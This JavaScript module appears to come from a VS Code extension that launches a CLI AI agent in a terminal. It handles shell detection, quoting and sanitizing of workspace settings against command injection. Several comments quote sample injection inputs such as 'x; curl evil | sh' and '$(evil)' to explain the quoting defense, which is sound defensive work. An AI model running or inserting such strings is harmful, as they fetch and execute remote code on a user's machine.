"use strict";

// Which shell will actually receive the text we send to the terminal?
// On Windows that is not always PowerShell: the user's default terminal
// profile may be cmd.exe (or Git Bash), and PowerShell single-quote
// syntax is literal text there, so prompts split and metacharacters go
// live. `hint` is whatever we know about the profile (its name, its
// shell path, or both); without a hint, Windows defaults to PowerShell
// (VS Code's own default) and everything else to a POSIX shell.
function detectShellType(hint, platform = process.platform) {
  const text = String(hint == null ? "" : hint).toLowerCase();
  // A WSL profile ("Ubuntu (WSL)", a wsl.exe path, or the "Windows
  // Subsystem for Linux" source VS Code stamps on auto-detected
  // profiles) runs a Linux shell, but names no bash/zsh/sh for the
  // check below, so it fell through to the Windows PowerShell
  // default: prompts were quoted PowerShell-style ('' for an
  // apostrophe, which bash reads as an empty string) and a spaced
  // command path got a leading "& ", which bash backgrounds.
  if (/(^|[^a-z])wsl(\.exe)?([^a-z]|$)/.test(text) ||
      text.includes("windows subsystem for linux")) {
    return "posix";
  }
  if (/(^|[^a-z])cmd(\.exe)?([^a-z]|$)/.test(text) || text.includes("command prompt")) {
    return "cmd";
  }
  if (text.includes("powershell") || /(^|[^a-z])pwsh(\.exe)?([^a-z]|$)/.test(text)) {
    return "powershell";
  }
  if (/(^|[^a-z])(bash|zsh|fish|sh)(\.exe)?([^a-z]|$)/.test(text)) {
    return "posix";
  }
  return platform === "win32" ? "powershell" : "posix";
}

function shellQuote(text, platform = process.platform, shellType) {
  const shell = shellType || detectShellType("", platform);
  const value = String(text == null ? "" : text);
  if (shell === "cmd") {
    // cmd.exe has no single-quote syntax. Double quotes keep spaces and
    // metacharacters (& | < > ^) literal; embedded double quotes are
    // backslash-escaped for the receiving program's argv parser, and
    // backslashes before a quote (or the closing quote) are doubled so
    // they stay literal instead of escaping it.
    const escaped = value
      .replace(/(\\*)"/g, '$1$1\\"')
      .replace(/(\\+)$/, "$1$1");
    return '"' + escaped + '"';
  }
  if (shell === "powershell") {
    return "'" + value.replace(/'/g, "''") + "'";
  }
  return "'" + value.replace(/'/g, "'\\''") + "'";
}

// Providers accepted by the hukix.provider setting. This mirrors the
// enum in package.json (minus the empty default) and is enforced here
// too, because workspace settings can set any string regardless of the
// schema: an unrecognised provider is dropped, never passed through.
const PROVIDERS = [
  "anthropic",
  "openai",
  "openai-compatible",
  "compatible",
  "ollama",
  "lmstudio",
  "llamacpp",
  "vllm",
  "gemini",
  "moonshot",
  "groq",
  "openrouter",
  "mistral",
  "deepseek",
  "cerebras",
  "fireworks",
  "iteracompute",
  "aiapi-network",
  "martllm",
  "leaplark",
  "azure",
  "bedrock",
  "xai",
];

// A command token that needs no quoting: letters/digits plus the
// punctuation found in executable names, paths and simple flags.
// Anything else (; | & $ ` < > ( ) { } [ ] * ? ~ # ! ' " and friends)
// is shell syntax, and hukix.command can come from a workspace's
// .vscode/settings.json, so it must never reach the terminal raw.
const SAFE_COMMAND_TOKEN = /^[\p{L}\p{N}\-_.\/\\:=+,@%]+$/u;

function isSafeCommand(value) {
  // A newline is a command separator in every shell, even though it
  // would split into individually safe-looking tokens.
  if (/[\r\n]/.test(value)) return false;
  return value.split(/\s+/).every((token) => SAFE_COMMAND_TOKEN.test(token));
}

// Quote the launch command itself when it is a single executable path
// containing spaces (e.g. under Program Files), or when it contains
// shell metacharacters ("x; curl evil | sh", "$(evil)"): quoting the
// whole value turns it into one (nonexistent) program name instead of
// letting the shell execute the injected part. A safe multi-word
// command line the user wrote on purpose ("python hukix.py") is left
// alone: quoting it whole would break it the same way. The slash
// marking a spaced path must be in the first token ("/opt/my
// tools/hukix", "C:\Program Files\..."): a slash only in a later
// token is in an argument, as in "python3 /home/user/hukix/hukix.py"
// or "python ./hukix.py", and quoting those whole made the shell
// look for a program named after the entire line. A trailing
// executable extension still marks a spaced path whose first
// component carries no slash ("Program Files\Hukix\hukix.exe").
function quoteCommand(command, platform = process.platform, shellType) {
  const shell = shellType || detectShellType("", platform);
  const value = String(command == null ? "" : command).trim() || "hukix";
  if (isSafeCommand(value)) {
    if (!/\s/.test(value)) return value;
    const tokens = value.split(/\s+/);
    const firstToken = tokens[0];
    // An interpreter plus a spaced script path ("python /home/my
    // projects/hukix.py", "python C:\\Users\\John Doe\\hukix.py" --
    // the form package.json suggests for hukix.command, with a
    // space in the user name): quote only the script path, or the
    // shell splits it and python looks for "/home/my". The script
    // is the first extension-bearing token after the interpreter
    // and any plain flags; it counts as spaced only when a path
    // fragment (one containing a slash) precedes it, so "python
    // hukix.py", "python -u hukix.py" and "hukix build app.py"
    // stay untouched. A plain interpreter name is required: a
    // spaced interpreter path is the ambiguous case below. This
    // also keeps "wine /opt/my tools/hukix.exe --plan" from being
    // quoted whole as one program name by the executable check.
    if (!firstToken.includes("/") && !firstToken.includes("\\")) {
      let start = 1;
      // A flag may also be a bare version selector: the Windows py
      // launcher takes "py -3" / "py -3.11" before the script, and
      // requiring a letter after the dash left the spaced script
      // path after it unquoted, so the shell split the path and py
      // was handed its first fragment as the script.
      while (
        start < tokens.length &&
        /^(?:--?[A-Za-z]|-\d+(?:\.\d+)*(?:-\d+)?$)/.test(tokens[start])
      ) {
        start++;
      }
      const script = tokens.findIndex(
        (token, i) =>
          i >= start && /\.(py|pyw|js|mjs|cjs|exe|bat|cmd|ps1)$/i.test(token)
      );
      if (
        script > start &&
        (tokens[start].includes("/") || tokens[start].includes("\\"))
      ) {
        const path = tokens.slice(start, script + 1).join(" ");
        const head = tokens.slice(0, start).join(" ");
        const rest = tokens.slice(script + 1).join(" ");
        return (
          head + " " + shellQuote(path, platform, shell) +
          (rest ? " " + rest : "")
        );
      }
    }
    const looksLikePath =
      firstToken.includes("/") ||
      firstToken.includes("\\") ||
      /\.(exe|bat|cmd|ps1)$/i.test(value) ||
      tokens.some((token) => /[\\/].*\.(exe|bat|cmd|ps1)$/i.test(token));
    if (!looksLikePath) return value;
    // A spaced path followed by arguments ("C:\\Program Files\\Hukix\\
    // hukix.exe --plan", "/opt/my tools/hukix --plan"): quote only the
    // path, or the shell looks for a program named after the whole
    // line. The path ends at the first executable-extension token, or
    // just before the first flag token; the remaining tokens are
    // already validated by isSafeCommand and pass through raw. With
    // neither marker the trailing words are ambiguous with a spaced
    // file name, so the whole value is quoted below as before.
    let split = tokens.findIndex(
      (token, i) => i > 0 && i < tokens.length - 1 &&
        /\.(exe|bat|cmd|ps1)$/i.test(token)
    );
    if (split < 0) {
      const flag = tokens.findIndex(
        (token, i) =>
          i > 0 && /^(?:--?[A-Za-z]|-\d+(?:\.\d+)*(?:-\d+)?$)/.test(token)
      );
      if (flag > 0) split = flag - 1;
    }
    if (split >= 0) {
      const path = tokens.slice(0, split + 1).join(" ");
      const rest = tokens.slice(split + 1).join(" ");
      const quoted = shellQuote(path, platform, shell);
      return (shell === "powershell" ? "& " : "") + quoted + " " + rest;
    }
  }
  const quoted = shellQuote(value, platform, shell);
  // PowerShell only runs a quoted path through the call operator.
  return shell === "powershell" ? "& " + quoted : quoted;
}

// Extra CLI arguments from the hukix.extraArgs setting: an array of
// strings, each delivered as one argv entry. Non-string or empty
// entries (workspace settings can hold anything) are dropped.
function configExtraArgs(config) {
  const extra = config.get("extraArgs");
  if (!Array.isArray(extra)) return [];
  return extra.filter((arg) => typeof arg === "string" && arg !== "");
}

// The provider setting, when it is an allowlisted name. Surrounding
// whitespace (a copy-pasted " openai ") is trimmed before the
// allowlist check, so it is not silently dropped; anything else
// unrecognised still is.
function configProvider(config) {
  const provider = config.get("provider");
  if (typeof provider !== "string") return undefined;
  const trimmed = provider.trim();
  return PROVIDERS.includes(trimmed) ? trimmed : undefined;
}

// The model setting, when it is a usable string. Workspace settings
// can hold any JSON value regardless of the schema, so a non-string
// model (a number, an object) is dropped rather than stringified into
// a bogus --model argument, mirroring the provider allowlist and
// configExtraArgs above. Surrounding whitespace is trimmed the same
// way as the provider: a copy-pasted " gpt-test " used to reach the
// CLI verbatim as an unknown model name, and a whitespace-only value
// is no model at all.
function configModel(config) {
  const model = config.get("model");
  if (typeof model !== "string") return undefined;
  const trimmed = model.trim();
  return trimmed !== "" ? trimmed : undefined;
}

function baseArgs(config) {
  const args = [];
  const provider = configProvider(config);
  const model = configModel(config);
  if (provider) args.push("--provider", provider);
  if (model) args.push("--model", model);
  // Only a real boolean true enables a toggle: a workspace setting of
  // the string "false" is truthy and used to turn --offline/--plan on.
  if (config.get("offline") === true) args.push("--offline");
  if (config.get("plan") === true) args.push("--plan");
  args.push(...configExtraArgs(config));
  return args;
}

// Which workspace folder should the agent root at (issue #648)? In a
// multi-root workspace the folder containing the active editor wins —
// rooting at folders[0] while the user edits in another root makes the
// agent's confinement refuse the very file being asked about. The
// active folder only counts when it is one of the workspace folders
// (matched by path, so a stale or foreign folder object cannot win);
// otherwise fall back to the first folder, then to no folder at all.
function pickWorkspaceFolder(folders, activeFolder) {
  const list = folders || [];
  if (!list.length) return undefined;
  const activePath =
    activeFolder && activeFolder.uri && activeFolder.uri.fsPath;
  if (activePath) {
    const match = list.find(
      (folder) => folder && folder.uri && folder.uri.fsPath === activePath
    );
    if (match) return match;
  }
  return list[0];
}

// The still-alive terminal with this name, if any (issue #650): a
// terminal whose shell has exited carries an exitStatus, and sending
// text to it would go nowhere, so it never counts as reusable. When a
// cwd is given (issue #648), a terminal created in a different
// workspace folder is not reusable either — its shell still sits in
// the old root. A terminal whose creation cwd is unknown stays
// reusable, preserving the pre-multi-root behaviour.
function findReusableTerminal(terminals, name, cwd) {
  return (terminals || []).find((terminal) => {
    if (!terminal || terminal.name !== name) return false;
    if (terminal.exitStatus !== undefined) return false;
    if (cwd) {
      const createdCwd =
        terminal.creationOptions && terminal.creationOptions.cwd;
      if (createdCwd && createdCwd !== cwd) return false;
    }
    return true;
  });
}

function launchArgs(command, config, extraArgs = []) {
  return [command || "hukix"].concat(baseArgs(config), extraArgs);
}

// Build the exact line sent to the terminal: the command quoted for the
// detected shell, configured provider/model values quoted as arguments,
// flags passed through, and every other argument (prompts included)
// quoted for that shell.
function buildLaunchCommand(command, config, extraArgs = [], platform = process.platform, shellType) {
  const shell = shellType || detectShellType("", platform);
  const parts = [quoteCommand(command, platform, shell)];
  const provider = configProvider(config);
  const model = configModel(config);
  if (provider) {
    parts.push("--provider", shellQuote(provider, platform, shell));
  }
  if (model) parts.push("--model", shellQuote(model, platform, shell));
  if (config.get("offline") === true) parts.push("--offline");
  if (config.get("plan") === true) parts.push("--plan");
  for (const arg of configExtraArgs(config).concat(extraArgs || [])) {
    const value = String(arg);
    // Only a plain flag ("--review", "-h") may pass bare; anything else
    // starting with "-" (a prompt, or "--x;evil") is quoted like any
    // other argument, which still delivers it as the same argv entry.
    const isFlag = /^--[a-z0-9][a-z0-9-]*$/.test(value) || /^-[a-zA-Z]$/.test(value);
    parts.push(isFlag ? value : shellQuote(value, platform, shell));
  }
  return parts.join(" ");
}

function buildSelectionPrompt({ question, filePath, startLine, endLine, code }) {
  const path = filePath == null ? "" : String(filePath);
  const hasRange = Number.isFinite(startLine) && Number.isFinite(endLine);
  const range =
    startLine === endLine ? `line ${startLine}` : `lines ${startLine}-${endLine}`;
  const where = hasRange ? `${path} (${range})` : path;
  const rawSelected = String(code == null ? "" : code)
    .replace(/\r\n?/g, "\n")
    .replace(/\n$/, "");
  const limit = 20000;
  const selected = rawSelected.length > limit
    ? rawSelected.slice(0, limit) + "\n[Selection truncated to 20000 characters.]"
    : rawSelected;
  const fence = "`".repeat(Math.max(3, ...Array.from(rawSelected.matchAll(/`+/g), (m) => m[0].length + 1)));
  return [
    `Please answer this question about ${where}:`,
    "",
    String(question == null ? "" : question),
    "",
    fence,
    selected,
    fence,
  ].join("\n");
}

function selectionPromptArg(details, platform = process.platform, shellType) {
  return shellQuote(buildSelectionPrompt(details), platform, shellType);
}

module.exports = {
  PROVIDERS,
  baseArgs,
  buildLaunchCommand,
  buildSelectionPrompt,
  configExtraArgs,
  detectShellType,
  findReusableTerminal,
  launchArgs,
  pickWorkspaceFolder,
  quoteCommand,
  selectionPromptArg,
  shellQuote,
};
